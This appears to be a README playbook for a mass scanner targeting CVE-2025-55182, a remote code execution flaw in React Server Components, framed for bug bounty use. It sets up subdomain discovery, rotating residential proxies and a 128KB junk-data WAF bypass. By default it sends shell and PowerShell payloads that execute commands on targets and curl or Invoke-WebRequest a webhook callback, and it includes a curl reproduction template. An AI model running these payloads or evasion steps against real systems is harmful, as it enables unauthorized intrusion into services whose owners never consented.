# React2Shell Scanner Playbook v2.22

**Version:** v2.22 | **Updated:** December 8, 2025

Comprehensive scanner for CVE-2025-55182 (React Server Components RCE). Includes active RCE payload testing, OS fingerprinting, WAF bypass, and callback verification.

---

## Table of Contents

1. [What's New](#whats-new-in-v219)
2. [Prerequisites](#prerequisites)
3. [Initial Setup](#initial-setup)
4. [Quick Start](#quick-start)
5. [Understanding Scan Modes](#scan-modes)
6. [Advanced Features](#advanced-features)
7. [Results & Reporting](#results--reporting)
8. [Running Scans](#running-scans)
9. [Troubleshooting](#troubleshooting)
10. [Command Reference](#command-reference)
11. [References](#references)

---

## What's New in v2.19+

The scanner now includes **aggressive RCE payload testing by default**:

| Feature | Description |
|---------|-------------|
| **Multiple payloads** | Assetnote math calc, lachlan2k POCs, PowerShell |
| **OS fingerprinting** | Auto-detects Windows/Linux, uses appropriate payloads |
| **WAF bypass** | 128KB junk data prepending to evade inspection |
| **Stop-on-RCE** | Scanning stops immediately when RCE confirmed |
| **Callback verification** | Webhook support for definitive proof |
| **Reproduction steps** | Full instructions for bug bounty analysts |

---

## Prerequisites

Before starting, ensure you have:

- **Linux VPS** (Ubuntu/Debian recommended)
- **Proxy service** account ([Webshare.io](https://proxy.webshare.io/) recommended)
- **Optional:** NVD API key ([Request here](https://nvd.nist.gov/developers/request-an-api-key))
- **Optional:** Webhook.site URL for callback verification

---

## Initial Setup

### Step 1: Install Dependencies

```bash
# Update system
sudo apt update

# Install Python 3.8+ and pip
sudo apt install python3 python3-pip python3-venv -y

# Install Go 1.24+
sudo rm -rf /usr/local/go
cd /tmp
wget https://go.dev/dl/go1.24.11.linux-amd64.tar.gz
sudo tar -C /usr/local -xzf go1.24.11.linux-amd64.tar.gz
rm go1.24.11.linux-amd64.tar.gz

# Update PATH
echo 'export PATH=$PATH:/usr/local/go/bin:~/go/bin' >> ~/.bashrc
source ~/.bashrc

# Install Go tools
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest

# Install jq and screen
sudo apt install jq screen git -y
```

### Step 2: Setup Project

```bash
# Clone repository
git clone <your-repo-url>
cd React2Shell

# Create virtual environment
python3 -m venv venv
source venv/bin/activate

# Install dependencies
pip install -r requirements.txt

# Make scripts executable
chmod +x *.py *.sh
```

### Step 3: Configure API Credentials

#### Proxy (REQUIRED)

Get credentials from [Webshare.io](https://proxy.webshare.io/):
1. Dashboard → Proxy List → Rotating Residential
2. Copy username and password

**Set environment variable:**
```bash
export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"' >> ~/.bashrc
source ~/.bashrc
```

**Important:** Don't use `sudo` - it doesn't preserve environment variables.

#### NVD API Key (Optional)

Get free API key from [NVD](https://nvd.nist.gov/developers/request-an-api-key):

**Set environment variable:**
```bash
export NVD_API_KEY="your-api-key-here"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export NVD_API_KEY="your-api-key-here"' >> ~/.bashrc
source ~/.bashrc
```

**Benefits:**
- Without key: Local CVE database only
- With key: Live NVD queries, higher rate limits

#### Callback URL (Recommended for RCE Verification)

1. Go to https://webhook.site
2. Copy your unique URL
3. Set environment variable:

```bash
export CALLBACK_URL="https://webhook.site/YOUR-ID"
```

**Make it persistent:**
```bash
echo 'export CALLBACK_URL="https://webhook.site/YOUR-ID"' >> ~/.bashrc
source ~/.bashrc
```

**What to look for:** When RCE is successful, your webhook receives `GET /YOUR-ID?r=11111`. The `r=11111` proves the server executed `$((41*271))`.

---

## Quick Start

Once setup is complete, you can start scanning immediately:

### 1. Configure Screen (Recommended for Long Scans)

Screen keeps scans running after disconnecting from SSH. **Highly recommended** for production scans:

**One-time setup:**
```bash
# Create screen configuration file
cat > ~/.screenrc << 'EOF'
# Enable scrollback buffer
defscrollback 10000

# Automatically detach on hangup (keeps session alive)
autodetach on

# Enable visual bell
vbell off
EOF
```

**Start a screen session:**
```bash
# Start new session with name
screen -S scan-session

# To detach: Press Ctrl+A, then D
# To reattach later: screen -r scan-session
# To list sessions: screen -ls
```

### 2. Create Target File

```bash
echo "target.com" > domains.txt
# Or add multiple domains, one per line
```

### 3. Run a Scan

```bash
# If using screen, you should already be in a screen session
# If not, start one: screen -S scan-session

# Activate virtual environment (if not already active)
source venv/bin/activate

# Full aggressive scan (default) - RCE payloads enabled
# Note: If CALLBACK_URL is set as environment variable, it will be used automatically
./fast_scan.sh domains.txt program-name

# With explicit callback URL (overrides env var if set)
./fast_scan.sh domains.txt program-name --callback "https://webhook.site/YOUR-ID"

# Safe mode (indicator-only, no RCE execution)
./fast_scan.sh domains.txt program-name --safe-mode
```

**Important:** 
- If `CALLBACK_URL` is set as an environment variable (from Initial Setup), aggressive mode will **automatically use it** for RCE verification. No need to specify `--callback` unless you want to override it.
- If you're running a long scan, detach from screen (Ctrl+A, then D) so it continues running even if your SSH connection drops.

### 4. Check Results

```bash
# View all RCE confirmed targets
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true)'

# Get key details
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true) | {url, payload: .rce_test.payload_used, endpoint: .rce_test.successful_endpoint}'
```

---

## Scan Modes

### Aggressive Mode (Default)

Sends RCE payloads to confirm vulnerability:

```bash
./fast_scan.sh domains.txt program-name
```

**Automatic Callback Usage:** If `CALLBACK_URL` is set as an environment variable (configured in Initial Setup), aggressive mode will **automatically use it** for RCE verification. You don't need to specify `--callback` unless you want to override the environment variable.

**What it does:**
1. OS fingerprints target (Windows/Linux)
2. Sends appropriate payloads (Unix shell / PowerShell)
3. Checks for RCE confirmation (X-Action-Redirect header, response body, callback if configured)
4. If RCE confirmed → stops scanning, reports immediately
5. If not confirmed → continues with indicator-based detection

**Output on RCE confirmation:**
```
================================================================================
[!!! RCE CONFIRMED !!!] https://target.com
================================================================================

  TARGET DETAILS:
  ---------------
  URL: https://target.com
  Payload: unix_shell
  Endpoint: /_next/rsc
  OS Detected: linux
  Verification Method: x-action-redirect

  REQUEST DETAILS:
  ----------------
  Method: POST
  Full URL: https://target.com/_next/rsc
  Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

  Headers Sent:
    Content-Type: multipart/form-data; boundary=...
    Next-Action: x
    Accept: */*

  CURL COMMAND (for reproduction):
  ---------------------------------
  curl -X POST 'https://target.com/_next/rsc' \
    -H 'Content-Type: multipart/form-data; boundary=...' \
    -H 'Next-Action: x' \
    --data-raw '...'

================================================================================
[SCANNING STOPPED] - Target confirmed vulnerable
================================================================================

[!] Full reproduction steps saved to results JSON
[!] See 'reproduction_steps' field for bug bounty report
```

### Safe Mode (Indicator-Only)

No code execution, just detects indicators:

```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**What it checks:**
- React/Next.js version detection
- RSC endpoint discovery
- Flight protocol markers
- Server Actions detection
- WAF protection
- Package.json exposure

---

## Advanced Features

### Payload Variants

The scanner tries multiple payload variants based on OS:

| Payload | OS | Command |
|---------|-----|---------|
| `unix_shell` | Linux | `sh -c "result=$((41*271)); curl -s <callback>?r=$result"` |
| `windows_powershell` | Windows | `powershell -c "$r=41*271; Invoke-WebRequest -Uri '<callback>?r=$r'"` |
| `lachlan_simple` | Both | Flight protocol exploitation via Function constructor |
| `webpack_gadget` | Both | Webpack-specific gadget chain |

**Verification:** All payloads calculate `41 * 271 = 11111`. This result appears in:
- `X-Action-Redirect` header
- Response body
- Callback URL parameter (`?r=11111`)

### WAF Bypass

If initial payload is blocked (403), scanner automatically tries WAF bypass:

```
[Original payload] → 403 Blocked
[128KB junk + payload] → Success (WAF inspection buffer exceeded)
```

The junk data consists of random alphanumeric characters prepended to the payload body.

### Callback Verification

For definitive RCE proof, use a callback URL. See [Initial Setup - Step 3](#step-3-configure-api-credentials) for setup instructions.

---

## Results & Reporting

### Output Files

All files in `{program}-scan/` folder:

| File | Description |
|------|-------------|
| `{program}_subs.txt` | Discovered subdomains |
| `{program}_httpx.json` | Tech detection results |
| `{program}_react.txt` | Filtered React/Next.js URLs |
| `{program}_results.json` | **Main results with RCE confirmation** |
| `{program}_cve_enriched.json` | CVE-enriched results |
| `{program}_reports/` | Bug bounty reports |

### Results JSON Structure

```json
{
  "url": "https://target.com",
  "rce_confirmed": true,
  "confidence": "critical",
  "confidence_score": 100,
  "rce_test": {
    "rce_confirmed": true,
    "payload_used": "unix_shell",
    "successful_endpoint": "/_next/rsc",
    "os_detected": {"os": "linux", "confidence": "high"}
  },
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "body": "...",
    "response_status": 200
  },
  "curl_command": "curl -X POST ...",
  "reproduction_steps": "... (full analyst guide) ..."
}
```

### Bug Bounty Reporting

#### For RCE Confirmed Findings

The `reproduction_steps` field in results JSON contains a complete analyst guide:

1. **Vulnerability explanation** - CVE-2025-55182, affected versions
2. **Callback setup** - webhook.site instructions
3. **Request details** - headers, payload, expected result
4. **Curl command** - ready to copy/paste
5. **Verification methods** - what to look for
6. **Impact statement** - CVSS 10.0, attack scenarios
7. **Remediation** - upgrade instructions

#### Evidence to Collect

1. Screenshot of RCE confirmation output
2. Screenshot of webhook.site showing callback
3. The curl command from results
4. Response headers (especially `X-Action-Redirect`)

---

## Running Scans

### Screen Configuration (Recommended for Long Scans)

Screen allows scans to continue running after disconnecting from SSH. Configure it for better persistence:

**Create/Edit screen configuration file:**
```bash
nano ~/.screenrc
```

**Recommended settings for persistence:**
```bash
# Enable scrollback buffer (useful for reviewing scan output)
defscrollback 10000

# Set escape key to Ctrl+A (default)
escape ^Aa

# Enable visual bell instead of beep
vbell off

# Automatically detach on hangup (keeps session alive)
autodetach on

# Enable logging (optional - saves session output)
# logfile ~/screen-logs/screen-%t.log
# log on
```

**Common screen commands:**
```bash
# Start new session with name
screen -S scan-session

# List all sessions
screen -ls

# Reattach to session
screen -r scan-session

# Reattach even if attached elsewhere
screen -dr scan-session

# Detach from current session: Ctrl+A, then D
# Split window horizontally: Ctrl+A, then S
# Switch between windows: Ctrl+A, then Tab
# Kill current window: Ctrl+A, then K
```

**For automatic session recovery:**
```bash
# Add to ~/.bashrc to auto-start screen on login (optional)
if [ -z "$STY" ]; then
    screen -xRR
fi
```

### Full Attack Surface Scan

```bash
# Start screen session (keeps scan running after disconnect)
screen -S scan-session

# Activate environment
source venv/bin/activate

# Create domains file
echo "target.com" > domains.txt

# Run scan
./fast_scan.sh domains.txt program-name

# Detach: Ctrl+A, then D
# Reattach later: screen -r scan-session
```

### Re-scanning with Cached Results

Skip expensive discovery phases:

```bash
# Skip subfinder + httpx, use cached React endpoints
./fast_scan.sh program-name --use-react -o program-name-scan

# Skip subfinder only
./fast_scan.sh program-name --use-subs -o program-name-scan
```

### Single Target Testing

For quick single-target verification:

```bash
# Create single-target file
echo "https://target.com" > single.txt

# Run aggressive scan
python3 react_scanner_proxy.py -f single.txt --proxy "$PROXY" --callback "$CALLBACK_URL" -o result.json

# Or use math_poc.py for even quicker testing
python3 math_poc.py -u https://target.com --callback "$CALLBACK_URL"
```

---

## Troubleshooting

### "PROXY not set" error
```bash
export PROXY="http://user:pass@p.webshare.io:80"
# Don't use sudo - it doesn't preserve env vars
```

### SSL/Certificate errors
```bash
# For internal domains with custom CA
./fast_scan.sh domains.txt name --ca-cert /path/to/ca.pem
```

### Scan running slow
```bash
# Reduce threads
./fast_scan.sh domains.txt name -t 20

# Skip CVE correlation
./fast_scan.sh domains.txt name --no-correlate
```

### RCE not confirming but indicators found
- Target may have patched version
- WAF may be blocking (try manually with WAF bypass)
- Try different payload variant with `math_poc.py`

---

## Command Reference

### fast_scan.sh

```
Usage: ./fast_scan.sh DOMAINS_FILE OUTPUT_PREFIX [OPTIONS]

Options:
  -p, --proxy URL       Proxy URL (or set PROXY env var)
  -t, --threads N       Number of threads (default: 50)
  -o, --output DIR      Output directory
  -d, --depth N         Subdomain depth (1-5)
  -l, --log             Enable logging
  --ca-cert FILE        Custom CA certificate
  --no-correlate        Disable CVE correlation

Aggressive Mode Options (v2.22):
  --callback URL        Webhook for RCE verification (or set CALLBACK_URL env var)
  --safe-mode           Indicator-only (no RCE testing)
  --no-payload-test     Disable RCE payloads
  --no-waf-bypass       Disable WAF bypass

Cache Options:
  --use-react [FILE]    Skip discovery, use cached React endpoints
  --use-subs [FILE]     Skip subfinder, use cached subdomains
```

### react_scanner_proxy.py

```
Usage: python3 react_scanner_proxy.py -f TARGETS [OPTIONS]

Required:
  -f, --file FILE       Target URLs file

Options:
  --proxy URL           Proxy URL
  -o, --output FILE     Output JSON file
  -v, --verbose         Verbose output
  -t, --threads N       Threads (default: 5)
  --timeout N           Timeout seconds (default: 20)

Aggressive Mode (default ON):
  --callback URL        Webhook for RCE verification (or CALLBACK_URL env)
  --safe-mode           Disable all active testing
  --no-payload-test     Disable RCE payloads only
  --no-waf-bypass       Disable WAF bypass only
  --no-cve-correlation  Disable CVE correlation
```

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [Assetnote Scanner](https://github.com/assetnote/react2shell-scanner)
- [lachlan2k POCs](https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc)

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.
